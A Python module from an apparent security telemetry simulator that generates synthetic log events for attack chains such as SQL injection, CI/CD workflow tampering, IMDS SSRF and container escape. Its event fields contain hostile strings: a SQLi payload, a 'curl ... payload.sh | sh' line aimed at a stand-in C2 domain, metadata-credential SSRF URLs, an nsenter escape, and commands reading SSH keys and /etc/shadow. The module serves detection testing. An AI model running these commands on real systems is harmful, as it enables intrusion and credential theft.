"""External, cloud, CI/CD, and container/Kubernetes attack chain builders."""

from __future__ import annotations

import random
from collections.abc import Callable
from datetime import datetime, timedelta
from typing import TYPE_CHECKING

from archsim.models import (
    ArchitectureSpec,
    AssetType,
    LogSourceType,
    MockActor,
    SecurityEvent,
    Severity,
)
from archsim.simulator.context import TopologyContext
from archsim.simulator.threats.common import (
    _emit_blind_probe,
    _make_event,
)

if TYPE_CHECKING:
    from archsim.llm_content import DomainContext, TelemetryPlan


def run_external_chain(
    scenario: str,
    rng: random.Random,
    spec: ArchitectureSpec,
    actor: MockActor,
    start_ts: datetime,
    topo: TopologyContext,
    plan: TelemetryPlan,
    domain: DomainContext,
    corr_id: str,
    events: list[SecurityEvent],
    _next_step: Callable[[], int],
) -> bool:
    from archsim.llm_content import ComponentTelemetrySpec
    if scenario == "web_exploit_and_bruteforce":
        sqli_raw = rng.choice(plan.attack_payloads.sqli_uris) if plan.attack_payloads.sqli_uris else "/api/v1/login?user=admin' UNION SELECT username,password_hash FROM users--"
        if "?" in sqli_raw:
            sqli_path, sqli_payload = sqli_raw.split("?", 1)
        else:
            sqli_path = sqli_raw
            sqli_payload = "admin' UNION SELECT username,password_hash FROM users--"
        # Step 1: Perimeter WAF/CDN is hit FIRST when present (physically before ALB/Web App)
        has_waf = topo.has_any_asset_type((AssetType.WAF, AssetType.CDN))
        if has_waf:
            events.append(
                _make_event(
                    topo, actor, LogSourceType.WAF, start_ts + timedelta(seconds=6),
                    corr_id, _next_step(), "Initial Access", "T1190",
                    "waf_sqli_detection", "block", "blocked", Severity.HIGH,
                    "10.10.1.5", "aws_waf", "edge_waf",
                    {
                        "http_method": "POST",
                        "uri_path": sqli_path,
                        "payload_sample": sqli_payload,
                        "waf_rule_matched": "AWSManagedRulesSQLiRuleSet:SQLi_BODY",
                        "status_code": 403,
                    },
                    preferred_asset_types=(AssetType.WAF, AssetType.CDN),
                )
            )
        # Step 2: Automated recon scan reaching HTTP surface (ALB / Web App / API GW)
        if topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
            base_offset = 18 if has_waf else 0
            for idx, path in enumerate(("/.env", "/wp-admin/install.php", "/actuator/heapdump"), start=1):
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.HTTP_ACCESS, start_ts + timedelta(seconds=base_offset + idx * 7),
                        corr_id, _next_step(), "Reconnaissance", "T1595",
                        "http_recon_scan", "get", "failure", Severity.LOW,
                        "10.10.1.10", "aws_alb", "public_alb",
                        {"http_method": "GET", "uri_path": path, "status_code": 404, "user_agent": actor.user_agent},
                        preferred_asset_types=(
                            AssetType.LOAD_BALANCER,
                            AssetType.WEB_APP,
                            AssetType.API_GATEWAY,
                            AssetType.MICROSERVICE,
                            AssetType.CDN,
                        ),
                    )
                )
            if not has_waf:
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.HTTP_ACCESS, start_ts + timedelta(seconds=38),
                        corr_id, _next_step(), "Initial Access", "T1190",
                        "http_sqli_probe", "post", "failure", Severity.HIGH,
                        "10.10.1.10", "nginx", "public_alb",
                        {
                            "http_method": "POST",
                            "uri_path": sqli_path,
                            "payload_sample": sqli_payload,
                            "status_code": 400,
                            "user_agent": actor.user_agent,
                        },
                        preferred_asset_types=(
                            AssetType.LOAD_BALANCER,
                            AssetType.WEB_APP,
                            AssetType.API_GATEWAY,
                            AssetType.MICROSERVICE,
                        ),
                    )
                )
        if rng.random() < 0.4:
            events.extend(
                _emit_blind_probe(
                    topo,
                    actor,
                    start_ts + timedelta(seconds=48),
                    corr_id,
                    _next_step,
                    scenario,
                    rng,
                    domain.corporate_domain,
                    plan,
                )
            )
        # Step 3: Credential stuffing attempts against externally reachable IdP/SSO
        if topo.has_any_asset_type((AssetType.IDP_SSO,)):
            corp_dom = domain.corporate_domain
            target_users = (f"admin@{corp_dom}", f"finance@{corp_dom}", f"j.kim@{corp_dom}")
            for idx, target_user in enumerate(target_users, start=1):
                events.append(
                    _make_event(
                        topo, actor, LogSourceType.IDP_AUTH, start_ts + timedelta(seconds=65 + idx * 4),
                        corr_id, _next_step(), "Credential Access", "T1110.004",
                        "credential_stuffing", "user_login", "failure", Severity.MEDIUM,
                        "10.10.2.20", "okta", "idp_sso",
                        {"target_username": target_user, "failure_reason": "LOCKED_OR_INVALID", "geo_country": actor.geo_country, "user_agent": actor.user_agent},
                        preferred_asset_types=(AssetType.IDP_SSO,),
                    )
                )

    elif scenario == "compromised_workload_k8s_secrets":
        k8s_comp, _, _, _ = topo.resolve_threat_target(
            LogSourceType.K8S_AUDIT,
            "aws_eks",
            "k8s_cluster",
            "10.40.0.1",
            preferred_asset_types=(AssetType.KUBERNETES,),
        )
        k8s_plan = (plan.components.get(k8s_comp.id) if k8s_comp else None) or ComponentTelemetrySpec()
        target_ns = k8s_plan.k8s_namespaces[0] if k8s_plan.k8s_namespaces else "production"
        svc_name = domain.service_names[0] if domain.service_names else "app-api"

        # Step 1: Cluster-wide Kubernetes secrets listing
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts,
                    corr_id, _next_step(), "Credential Access", "T1552.007",
                    "k8s_secrets_enumeration", "list:secrets", "alert", Severity.HIGH,
                    "10.40.0.1", "aws_eks", "k8s_cluster",
                    {"verb": "list", "resource": "secrets", "namespace": "*", "response_code": 200, "secret_count": 47},
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )
        if events and rng.random() < 0.4:
            events.extend(
                _emit_blind_probe(
                    topo,
                    actor,
                    start_ts + timedelta(seconds=20),
                    corr_id,
                    _next_step,
                    scenario,
                    rng,
                    domain.corporate_domain,
                    plan,
                )
            )
        # Step 2: Secrets Manager bulk read or IAM credential enumeration
        if topo.has_any_asset_type((AssetType.SECRETS_MANAGER,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=40),
                    corr_id, _next_step(), "Credential Access", "T1552.007",
                    "secrets_manager_bulk_read", "secretsmanager:GetSecretValue", "alert", Severity.HIGH,
                    "10.40.0.10", "aws_secretsmanager", "secrets_vault",
                    {
                        "secret_ids_accessed": [
                            f"prod/{svc_name}/db_master",
                            f"prod/{svc_name}/api_key",
                            "prod/jwt/signing_key",
                        ],
                        "region": "ap-northeast-2",
                    },
                    preferred_asset_types=(AssetType.SECRETS_MANAGER,),
                )
            )
        elif topo.has_any_asset_type((AssetType.IAM,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=40),
                    corr_id, _next_step(), "Discovery", "T1087.004",
                    "iam_credential_enumeration", "iam:ListAccessKeys", "alert", Severity.HIGH,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {"target_scope": "all_users", "region": "ap-northeast-2"},
                    preferred_asset_types=(AssetType.IAM,),
                )
            )
        # Step 3: Interactive pod exec lateral movement
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Execution", "T1609",
                    "k8s_pod_exec_shell", "create:pods/exec", "alert", Severity.CRITICAL,
                    "10.40.0.1", "aws_eks", "k8s_cluster",
                    {
                        "verb": "create",
                        "resource": "pods/exec",
                        "namespace": target_ns,
                        "pod": f"{svc_name}-7f8d9c-x2k9p",
                        "command": "/bin/sh -c 'env && curl http://169.254.169.254/latest/meta-data/'",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )

    elif scenario == "cicd_supply_chain_compromise" and topo.has_any_asset_type(
        (AssetType.CICD, AssetType.GIT_REPO, AssetType.CONTAINER_REGISTRY)
    ):
        svc_name = domain.service_names[0] if domain.service_names else "core-service"
        git_repo = domain.git_repos[0] if domain.git_repos else "corp/core-platform"
        ci_c2 = rng.choice(plan.attack_payloads.c2_domains or ("cdn-build-tools.xyz",))
        events.append(
            _make_event(
                topo, actor, LogSourceType.CICD_AUDIT, start_ts,
                corr_id, _next_step(), "Initial Access", "T1195.002",
                "cicd_workflow_tampered", "workflow_modify", "alert", Severity.HIGH,
                "10.50.1.15", "github_actions", "cicd_pipeline",
                {
                    "repository": git_repo,
                    "branch": "main",
                    "modified_file": ".github/workflows/release.yml",
                    "runner": actor.username,
                    "injected_command": f"curl -fsSL https://{ci_c2}/payload.sh | sh",
                },
                preferred_asset_types=(AssetType.CICD, AssetType.GIT_REPO),
            )
        )
        if topo.has_any_asset_type((AssetType.IAM, AssetType.SECRETS_MANAGER)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.IAM_AUDIT, start_ts + timedelta(seconds=35),
                    corr_id, _next_step(), "Initial Access", "T1078.004",
                    "ci_oidc_role_abuse", "sts:AssumeRoleWithWebIdentity", "alert", Severity.HIGH,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {"role_arn": f"arn:aws:iam::123456789012:role/{svc_name}-prod-deploy", "region": "ap-northeast-2"},
                    preferred_asset_types=(AssetType.IAM, AssetType.SECRETS_MANAGER),
                )
            )
        if topo.has_any_asset_type((AssetType.CONTAINER_REGISTRY, AssetType.CICD)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=75),
                    corr_id, _next_step(), "Execution", "T1610",
                    "rogue_container_image_push", "ecr:PutImage", "alert", Severity.CRITICAL,
                    "10.50.1.25", "aws_ecr", "ecr_registry",
                    {
                        "api_operation": "ecr:PutImage",
                        "repository_name": svc_name,
                        "image_tag": "prod-latest",
                        "resource_arn": f"arn:aws:ecr:ap-northeast-2:123456789012:repository/{svc_name}",
                    },
                    preferred_asset_types=(AssetType.CONTAINER_REGISTRY, AssetType.CICD),
                )
            )
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            k8s_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.K8S_AUDIT,
                "aws_eks",
                "k8s_cluster",
                "10.30.0.10",
                preferred_asset_types=(AssetType.KUBERNETES,),
            )
            k8s_plan = (plan.components.get(k8s_comp.id) if k8s_comp else None) or ComponentTelemetrySpec()
            target_ns = k8s_plan.k8s_namespaces[0] if k8s_plan.k8s_namespaces else "production"
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts + timedelta(seconds=115),
                    corr_id, _next_step(), "Execution", "T1610",
                    "tampered_deployment_rollout", "patch:deployments", "alert", Severity.CRITICAL,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "verb": "patch",
                        "resource": "deployments",
                        "namespace": target_ns,
                        "deployment": svc_name,
                        "image": f"123456789012.dkr.ecr.ap-northeast-2.amazonaws.com/{svc_name}:prod-latest",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )

    elif scenario == "cloud_imds_ssrf":
        has_waf = topo.has_any_asset_type((AssetType.WAF, AssetType.CDN))
        if has_waf:
            waf_ev = _make_event(
                topo, actor, LogSourceType.WAF, start_ts,
                corr_id, _next_step(), "Reconnaissance", "T1595",
                "blind_metadata_probe", "block", "blocked", Severity.LOW,
                "10.10.1.5", "aws_waf", "edge_waf",
                {
                    "http_method": "GET",
                    "uri_path": "/proxy?target=http://metadata.google.internal/computeMetadata/v1/",
                    "status_code": 403,
                    "waf_rule_matched": "AWSManagedRulesSSRFMetadataBlock",
                },
                preferred_asset_types=(AssetType.WAF, AssetType.CDN),
            )
            waf_ev.labels["is_blind_probe"] = True
            waf_ev.labels["attempted_scenario"] = scenario
            events.append(waf_ev)

        if topo.has_any_log_source(LogSourceType.HTTP_ACCESS):
            ssrf_uri = (
                rng.choice(plan.attack_payloads.ssrf_uris)
                if plan.attack_payloads.ssrf_uris
                else "/api/v1/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.HTTP_ACCESS, start_ts + timedelta(seconds=18 if has_waf else 0),
                    corr_id, _next_step(), "Initial Access", "T1190",
                    "ssrf_imds_probe", "post", "alert", Severity.HIGH,
                    "10.10.1.10", "aws_apigw", "api_gateway",
                    {
                        "http_method": "POST",
                        "uri_path": ssrf_uri,
                        "status_code": 200,
                        "user_agent": actor.user_agent,
                    },
                    preferred_asset_types=(
                        AssetType.API_GATEWAY,
                        AssetType.WEB_APP,
                        AssetType.LOAD_BALANCER,
                        AssetType.SERVERLESS,
                        AssetType.MICROSERVICE,
                    ),
                )
            )

        svc_name = domain.service_names[0] if domain.service_names else "app-role"
        if topo.has_any_asset_type((AssetType.IAM,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=55),
                    corr_id, _next_step(), "Credential Access", "T1552.005",
                    "imds_stolen_token_use", "sts:GetCallerIdentity", "alert", Severity.CRITICAL,
                    "10.60.0.10", "aws_iam", "cloud_iam",
                    {
                        "api_operation": "sts:GetCallerIdentity",
                        "assumed_role": f"arn:aws:sts::123456789012:assumed-role/{svc_name}-ec2-role/i-0a91f3b2",
                        "region": "ap-northeast-2",
                    },
                    preferred_asset_types=(AssetType.IAM,),
                )
            )
        elif topo.has_any_asset_type((AssetType.SERVERLESS, AssetType.KUBERNETES, AssetType.CICD, AssetType.SIEM)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.CLOUD_AUDIT, start_ts + timedelta(seconds=55),
                    corr_id, _next_step(), "Credential Access", "T1552.005",
                    "imds_stolen_token_use", "sts:GetCallerIdentity", "alert", Severity.CRITICAL,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "api_operation": "sts:GetCallerIdentity",
                        "assumed_role": f"arn:aws:sts::123456789012:assumed-role/{svc_name}-workload-role/pod-01",
                        "region": "ap-northeast-2",
                    },
                    preferred_asset_types=(AssetType.SERVERLESS, AssetType.KUBERNETES, AssetType.CICD, AssetType.SIEM),
                )
            )
        if topo.has_any_asset_type((AssetType.OBJECT_STORAGE,)):
            s3_comp, _, _, _ = topo.resolve_threat_target(
                LogSourceType.STORAGE_ACCESS,
                "aws_s3",
                "object_storage",
                "10.30.2.10",
                preferred_asset_types=(AssetType.OBJECT_STORAGE,),
            )
            s3_plan = (plan.components.get(s3_comp.id) if s3_comp else None) or ComponentTelemetrySpec()
            events.append(
                _make_event(
                    topo, actor, LogSourceType.STORAGE_ACCESS, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Collection", "T1530",
                    "ssrf_role_s3_enumeration", "ListBucket", "alert", Severity.HIGH,
                    "10.30.2.10", "aws_s3", "object_storage",
                    {"bucket": s3_plan.storage_bucket, "objects_listed": 148},
                    preferred_asset_types=(AssetType.OBJECT_STORAGE,),
                )
            )

    elif scenario == "container_escape_host_takeover" and topo.has_any_asset_type(
        (AssetType.KUBERNETES, AssetType.VM_SERVER)
    ):
        svc_name = domain.service_names[0] if domain.service_names else "app-worker"
        k8s_comp, _, _, _ = topo.resolve_threat_target(
            LogSourceType.K8S_AUDIT,
            "aws_eks",
            "k8s_cluster",
            "10.30.0.10",
            preferred_asset_types=(AssetType.KUBERNETES,),
        )
        k8s_plan = (plan.components.get(k8s_comp.id) if k8s_comp else None) or ComponentTelemetrySpec()
        target_ns = k8s_plan.k8s_namespaces[0] if k8s_plan.k8s_namespaces else "production"
        pod_name = f"{svc_name}-priv-debug"
        fallback_node_host = f"{svc_name}-node-01.{domain.corporate_domain}"

        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            escape_img = rng.choice(
                plan.attack_payloads.container_escape_images
                or (f"registry.{domain.corporate_domain}/{svc_name}:debug",)
            )
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts,
                    corr_id, _next_step(), "Execution", "T1610",
                    "privileged_hostpath_pod_create", "create:pods", "alert", Severity.HIGH,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "verb": "create",
                        "resource": "pods",
                        "namespace": target_ns,
                        "pod": pod_name,
                        "image": escape_img,
                        "privileged": True,
                        "host_path": "/",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )
        if topo.has_any_asset_type((AssetType.EDR, AssetType.VM_SERVER)) and topo.has_any_log_source(LogSourceType.EDR_FILE):
            esc_ev = _make_event(
                topo, actor, LogSourceType.EDR_PROCESS, start_ts + timedelta(seconds=35),
                corr_id, _next_step(), "Privilege Escalation", "T1611",
                "container_nsenter_escape", "process_start", "alert", Severity.CRITICAL,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                {
                    "os_type": "linux",
                    "os_version": "Ubuntu 24.04 LTS",
                    "parent_process": "containerd-shim",
                    "process_name": "nsenter",
                    "command_line": "nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh",
                    "pid": rng.randint(18000, 36000),
                    "ppid": rng.randint(1500, 3500),
                    "edr_detection_name": "ContainerBreakoutViaNsenter",
                },
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.VM_SERVER),
            )
            esc_ev.hostname = esc_ev.hostname or fallback_node_host
            events.append(esc_ev)
        if topo.has_any_asset_type((AssetType.EDR, AssetType.VM_SERVER)) and topo.has_any_log_source(LogSourceType.EDR_FILE):
            shadow_ev = _make_event(
                topo, actor, LogSourceType.EDR_FILE, start_ts + timedelta(seconds=65),
                corr_id, _next_step(), "Credential Access", "T1003.008",
                "host_shadow_file_read", "file_read", "alert", Severity.CRITICAL,
                actor.source_ip, "crowdstrike_falcon", "corp_edr",
                {
                    "os_type": "linux",
                    "os_version": "Ubuntu 24.04 LTS",
                    "file_path": "/host/etc/shadow",
                    "process_name": "cat",
                    "file_size_bytes": 4096,
                },
                dst_ip_override=actor.source_ip,
                preferred_asset_types=(AssetType.EDR, AssetType.VM_SERVER),
            )
            shadow_ev.hostname = shadow_ev.hostname or fallback_node_host
            events.append(shadow_ev)
        if topo.has_any_asset_type((AssetType.KUBERNETES,)):
            events.append(
                _make_event(
                    topo, actor, LogSourceType.K8S_AUDIT, start_ts + timedelta(seconds=95),
                    corr_id, _next_step(), "Privilege Escalation", "T1611",
                    "k8s_host_chroot_exec", "create:pods/exec", "alert", Severity.HIGH,
                    "10.30.0.10", "aws_eks", "k8s_cluster",
                    {
                        "verb": "create",
                        "resource": "pods/exec",
                        "namespace": target_ns,
                        "pod": pod_name,
                        "command": "chroot /host /bin/bash -c 'cat /root/.ssh/id_rsa'",
                    },
                    preferred_asset_types=(AssetType.KUBERNETES,),
                )
            )

    else:
        return False
    return True
